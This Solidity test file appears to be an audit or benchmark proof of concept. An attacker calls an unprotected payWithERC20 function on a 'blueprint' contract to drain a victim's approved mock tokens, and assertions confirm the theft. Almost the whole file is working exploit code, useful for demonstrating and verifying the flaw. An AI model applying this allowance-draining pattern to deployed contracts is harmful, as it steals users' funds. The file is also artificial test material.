// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_432_L08b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address victim = address(0x1111);
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Normal owner setup: register standard payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(feeWallet);

        // Victim approves the protocol's payment token (normal setup for using the protocol)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker abuses the public, unprotected payWithERC20 to pull victim's approved tokens
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), victimBefore, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), attackerBefore + victimBefore, "attacker should steal victim tokens");
        assertEq(mockToken.balanceOf(victim), 0, "victim should lose all tokens");
    }
}
